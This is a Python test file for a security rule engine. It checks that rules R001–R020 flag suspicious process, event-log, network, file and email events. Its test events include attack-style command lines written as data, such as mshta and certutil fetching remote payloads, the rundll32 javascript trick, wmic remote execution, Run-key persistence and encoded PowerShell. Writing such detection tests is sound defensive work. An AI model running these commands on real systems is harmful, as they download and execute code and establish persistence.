from backend.rules.engine import RuleEngine


def test_r001_office_spawns_powershell():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "process",
        "type": "process_start",
        "host": "DESKTOP01",
        "details": {
            "parent_name": "winword.exe",
            "name": "powershell.exe",
            "pid": 1234
        }
    }

    alerts = engine.evaluate(event)

    assert len(alerts) == 1
    assert alerts[0]["rule_id"] == "R001"


def test_r001_ignores_chrome():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "process",
        "type": "process_start",
        "host": "DESKTOP01",
        "details": {
            "parent_name": "chrome.exe",
            "name": "powershell.exe",
            "pid": 1234
        }
    }

    alerts = engine.evaluate(event)

    assert len(alerts) == 0
def test_r002_failed_logon_positive():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "eventlog",
        "type": "eventlog_entry",
        "host": "DESKTOP01",
        "details": {
            "log_type": "Security",
            "event_id": 4625
        }
    }

    alerts = engine.evaluate(event)

    assert len(alerts) == 1
    assert alerts[0]["rule_id"] == "R002"


def test_r002_failed_logon_negative():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "eventlog",
        "type": "eventlog_entry",
        "host": "DESKTOP01",
        "details": {
            "log_type": "Application",
            "event_id": 4625
        }
    }

    alerts = engine.evaluate(event)

    assert len(alerts) == 0


def test_r015_ignores_loopback_service_on_common_port():
    engine = RuleEngine("backend/rules/rules.yaml")
    event = {
        "source": "network",
        "type": "connection",
        "details": {"remote_addr": "127.0.0.1:4444"},
    }

    assert engine.evaluate(event) == []


def test_r015_detects_ipv6_destination_on_common_port():
    engine = RuleEngine("backend/rules/rules.yaml")
    event = {
        "source": "network",
        "type": "connection",
        "details": {"remote_addr": "2001:db8::44:4444"},
    }

    assert [alert["rule_id"] for alert in engine.evaluate(event)] == ["R015"]


def test_r003_high_risk_url_positive():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "upload_url",
        "type": "url_check",
        "details": {
            "severity": "High",
            "url": "http://evil.com",
            "reasons": "malicious domain"
        }
    }

    alerts = engine.evaluate(event)

    assert len(alerts) == 1
    assert alerts[0]["rule_id"] == "R003"


def test_r003_high_risk_url_negative():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "upload_url",
        "type": "url_check",
        "details": {
            "severity": "Low",
            "url": "http://example.com",
            "reasons": "clean"
        }
    }

    alerts = engine.evaluate(event)

    assert len(alerts) == 0


def test_r004_mshta_positive():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "process",
        "type": "process_start",
        "host": "DESKTOP01",
        "details": {
            "name": "mshta.exe",
            "pid": 1001,
            "cmdline": "mshta.exe https://example.invalid/payload.hta"
        }
    }

    alerts = engine.evaluate(event)

    assert len(alerts) == 1
    assert alerts[0]["rule_id"] == "R004"


def test_r004_mshta_negative():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "process",
        "type": "process_start",
        "host": "DESKTOP01",
        "details": {
            "name": "notepad.exe",
            "pid": 1001,
            "cmdline": "notepad.exe"
        }
    }

    alerts = engine.evaluate(event)

    assert len(alerts) == 0


def test_r004_ignores_local_mshta_help_file():
    engine = RuleEngine("backend/rules/rules.yaml")
    event = {
        "source": "process",
        "type": "process_start",
        "details": {
            "name": "mshta.exe",
            "cmdline": r"mshta.exe C:\Program Files\Vendor\help.hta",
        },
    }

    assert engine.evaluate(event) == []


def test_r005_rundll32_positive():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "process",
        "type": "process_start",
        "host": "DESKTOP01",
        "details": {
            "name": "rundll32.exe",
            "pid": 1002,
            "cmdline": 'rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication"'
        }
    }

    alerts = engine.evaluate(event)

    assert len(alerts) == 1
    assert alerts[0]["rule_id"] == "R005"


def test_r005_rundll32_negative():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "process",
        "type": "process_start",
        "host": "DESKTOP01",
        "details": {
            "name": "explorer.exe",
            "pid": 1002,
            "cmdline": "explorer.exe"
        }
    }

    alerts = engine.evaluate(event)

    assert len(alerts) == 0


def test_r005_ignores_common_control_panel_launch():
    engine = RuleEngine("backend/rules/rules.yaml")
    event = {
        "source": "process",
        "type": "process_start",
        "details": {
            "name": "rundll32.exe",
            "cmdline": "rundll32.exe shell32.dll,Control_RunDLL",
        },
    }

    assert engine.evaluate(event) == []


def test_r006_certutil_positive():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "process",
        "type": "process_start",
        "host": "DESKTOP01",
        "details": {
            "name": "certutil.exe",
            "pid": 1003,
            "cmdline": "certutil.exe -urlcache -split -f https://example.invalid/payload"
        }
    }

    alerts = engine.evaluate(event)

    assert len(alerts) == 1
    assert alerts[0]["rule_id"] == "R006"


def test_r006_certutil_negative():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "process",
        "type": "process_start",
        "host": "DESKTOP01",
        "details": {
            "name": "calc.exe",
            "pid": 1003,
            "cmdline": "calc.exe"
        }
    }

    alerts = engine.evaluate(event)

    assert len(alerts) == 0


def test_r006_ignores_certutil_hashing():
    engine = RuleEngine("backend/rules/rules.yaml")
    event = {
        "source": "process",
        "type": "process_start",
        "details": {
            "name": "certutil.exe",
            "cmdline": "certutil.exe -hashfile application.exe SHA256",
        },
    }

    assert engine.evaluate(event) == []


def test_r007_wmic_positive():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "process",
        "type": "process_start",
        "host": "DESKTOP01",
        "details": {
            "name": "wmic.exe",
            "pid": 1004,
            "cmdline": 'wmic /node:"WORKSTATION02" process call create "notepad.exe"'
        }
    }

    alerts = engine.evaluate(event)

    assert len(alerts) == 1
    assert alerts[0]["rule_id"] == "R007"


def test_r007_wmic_negative():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "process",
        "type": "process_start",
        "details": {
            "name": "notepad.exe"
        }
    }

    assert len(engine.evaluate(event)) == 0


def test_r010_ignores_registry_query_of_run_key():
    engine = RuleEngine("backend/rules/rules.yaml")
    event = {
        "source": "process",
        "type": "process_start",
        "details": {
            "name": "reg.exe",
            "cmdline": r"reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
        },
    }

    assert engine.evaluate(event) == []


def test_r007_ignores_local_inventory_query():
    engine = RuleEngine("backend/rules/rules.yaml")
    event = {
        "source": "process",
        "type": "process_start",
        "details": {
            "name": "wmic.exe",
            "cmdline": "wmic os get caption,version",
        },
    }

    assert engine.evaluate(event) == []


def test_r008_schtasks_positive():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "process",
        "type": "process_start",
        "host": "DESKTOP01",
        "details": {
            "name": "schtasks.exe",
            "cmdline": "schtasks.exe /create /tn TestTask"
        }
    }

    alerts = engine.evaluate(event)

    assert len(alerts) == 1
    assert alerts[0]["rule_id"] == "R008"


def test_r008_schtasks_negative():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "process",
        "type": "process_start",
        "details": {
            "name": "schtasks.exe",
            "cmdline": "schtasks.exe /query"
        }
    }

    assert len(engine.evaluate(event)) == 0


def test_r008_ignores_task_query_with_switch_text_in_task_name():
    engine = RuleEngine("backend/rules/rules.yaml")
    event = {
        "source": "process",
        "type": "process_start",
        "details": {
            "name": "schtasks.exe",
            "cmdline": 'schtasks.exe /query /tn "Nightly /create reports"',
        },
    }

    assert engine.evaluate(event) == []


def test_r009_scheduled_task_created_positive():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "eventlog",
        "type": "eventlog_entry",
        "details": {
            "log_type": "Security",
            "event_id": 4698
        }
    }

    alerts = engine.evaluate(event)

    assert len(alerts) == 1
    assert alerts[0]["rule_id"] == "R009"


def test_r009_scheduled_task_created_negative():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "eventlog",
        "type": "eventlog_entry",
        "details": {
            "log_type": "Security",
            "event_id": 4624
        }
    }

    assert len(engine.evaluate(event)) == 0


def test_r010_registry_run_key_positive():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "process",
        "type": "process_start",
        "details": {
            "name": "reg.exe",
            "cmdline": r'reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run'
        }
    }

    alerts = engine.evaluate(event)

    assert len(alerts) == 1
    assert alerts[0]["rule_id"] == "R010"


def test_r010_registry_run_key_negative():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "process",
        "type": "process_start",
        "details": {
            "name": "reg.exe",
            "cmdline": r'reg query HKLM\Software'
        }
    }

    assert len(engine.evaluate(event)) == 0


def test_r011_security_log_cleared_positive():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "eventlog",
        "type": "eventlog_entry",
        "details": {
            "log_type": "Security",
            "event_id": 1102
        }
    }

    alerts = engine.evaluate(event)

    assert len(alerts) == 1
    assert alerts[0]["rule_id"] == "R011"


def test_r011_security_log_cleared_negative():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "eventlog",
        "type": "eventlog_entry",
        "details": {
            "log_type": "Application",
            "event_id": 1102
        }
    }

    assert len(engine.evaluate(event)) == 0


def test_r012_defender_config_changed_positive():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "eventlog",
        "type": "eventlog_entry",
        "details": {
            "source_name": "Microsoft-Windows-Windows Defender",
            "event_id": 5007
        }
    }

    alerts = engine.evaluate(event)

    assert len(alerts) == 1
    assert alerts[0]["rule_id"] == "R012"


def test_r012_ignores_matching_id_from_other_provider():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "eventlog",
        "type": "eventlog_entry",
        "details": {
            "source_name": "OtherProvider",
            "event_id": 5007
        }
    }

    assert len(engine.evaluate(event)) == 0


def test_r013_local_user_created_positive():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "eventlog",
        "type": "eventlog_entry",
        "details": {
            "log_type": "Security",
            "event_id": 4720
        }
    }

    alerts = engine.evaluate(event)

    assert len(alerts) == 1
    assert alerts[0]["rule_id"] == "R013"


def test_r013_local_user_created_negative():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "eventlog",
        "type": "eventlog_entry",
        "details": {
            "log_type": "Application",
            "event_id": 4720
        }
    }

    assert len(engine.evaluate(event)) == 0
def test_r014_double_extension_positive():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "filesystem",
        "type": "file_created",
        "details": {
            "path": "invoice.pdf.exe"
        }
    }

    alerts = engine.evaluate(event)

    assert len(alerts) == 1
    assert alerts[0]["rule_id"] == "R014"


def test_r014_double_extension_negative():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "filesystem",
        "type": "file_created",
        "details": {
            "path": "invoice.pdf"
        }
    }

    assert len(engine.evaluate(event)) == 0


def test_r015_c2_port_positive():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "network",
        "type": "connection",
        "details": {
            "remote_addr": "8.8.8.8:4444",
            "local_addr": "10.0.0.5:50000",
            "process_name": "evil.exe"
        }
    }

    alerts = engine.evaluate(event)

    assert len(alerts) == 1
    assert alerts[0]["rule_id"] == "R015"


def test_r015_c2_port_negative():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "network",
        "type": "connection",
        "details": {
            "remote_addr": "8.8.8.8:443"
        }
    }

    assert len(engine.evaluate(event)) == 0


def test_r016_failed_password_positive():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "upload_log",
        "type": "log_line",
        "details": {
            "message": "Failed password for root",
            "log_host": "server01"
        }
    }

    alerts = engine.evaluate(event)

    assert len(alerts) == 1
    assert alerts[0]["rule_id"] == "R016"


def test_r016_failed_password_negative():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "upload_log",
        "type": "log_line",
        "details": {
            "message": "Successful login",
            "log_host": "server01"
        }
    }

    assert len(engine.evaluate(event)) == 0


def test_r017_encoded_powershell_positive():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "upload_log",
        "type": "log_line",
        "details": {
            "process": "powershell.exe",
            "message": "powershell -enc SGVsbG8=",
            "log_host": "server01"
        }
    }

    alerts = engine.evaluate(event)

    assert len(alerts) == 1
    assert alerts[0]["rule_id"] == "R017"


def test_r017_encoded_powershell_negative():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "upload_log",
        "type": "log_line",
        "details": {
            "process": "powershell.exe",
            "message": "powershell Get-Process"
        }
    }

    assert len(engine.evaluate(event)) == 0


def test_r018_scheduled_task_log_positive():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "upload_log",
        "type": "log_line",
        "details": {
            "message": "Scheduled task created successfully",
            "log_host": "server01"
        }
    }

    alerts = engine.evaluate(event)

    assert len(alerts) == 1
    assert alerts[0]["rule_id"] == "R018"


def test_r018_scheduled_task_log_negative():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "upload_log",
        "type": "log_line",
        "details": {
            "message": "Task queried"
        }
    }

    assert len(engine.evaluate(event)) == 0


def test_r019_high_risk_email_positive():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "upload_email",
        "type": "email_header",
        "details": {
            "severity": "High",
            "subject": "Quarterly sales report",
            "reasons": "spoofing detected"
        }
    }

    alerts = engine.evaluate(event)

    assert any(a["rule_id"] == "R019" for a in alerts)


def test_r019_high_risk_email_negative():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "upload_email",
        "type": "email_header",
        "details": {
            "severity": "Low"
        }
    }

    assert len(engine.evaluate(event)) == 0


def test_r020_phishing_subject_positive():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "upload_email",
        "type": "email_header",
        "details": {
            "subject": "Urgent verify your account now",
            "from": "attacker@example.com"
        }
    }

    alerts = engine.evaluate(event)

    assert len(alerts) == 1
    assert alerts[0]["rule_id"] == "R020"


def test_r020_phishing_subject_negative():
    engine = RuleEngine("backend/rules/rules.yaml")

    event = {
        "source": "upload_email",
        "type": "email_header",
        "details": {
            "subject": "Urgent meeting tomorrow"
        }
    }

    assert len(engine.evaluate(event)) == 0